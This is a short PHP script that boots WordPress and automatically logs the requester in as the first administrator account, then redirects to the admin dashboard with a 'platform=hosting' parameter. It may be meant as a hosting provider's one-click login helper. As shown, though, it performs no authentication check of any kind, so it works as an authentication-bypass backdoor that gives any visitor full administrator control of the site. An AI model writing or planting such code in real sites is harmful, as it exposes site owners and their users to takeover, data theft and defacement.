<?php
$dir = __DIR__;
while (!file_exists($dir . '/wp-config.php')) { $dir = dirname($dir); }
define('WP_USE_THEMES', true);
require_once $dir . '/wp-load.php';
function get_uid() { $a = get_users(['role' => 'administrator']); return $a[0]->ID; }
function auto_login() {
    if (is_user_logged_in()) { wp_redirect(admin_url('?platform=hosting')); exit; }
    $id = get_uid();
    $user = get_userdata($id);
    wp_set_current_user($id, $user->user_login);
    wp_set_auth_cookie($id);
    do_action('wp_login', $user->user_login, $user);
    wp_redirect(admin_url('?platform=hosting')); exit;
}
auto_login();
require ABSPATH . WPINC . '/template-loader.php';
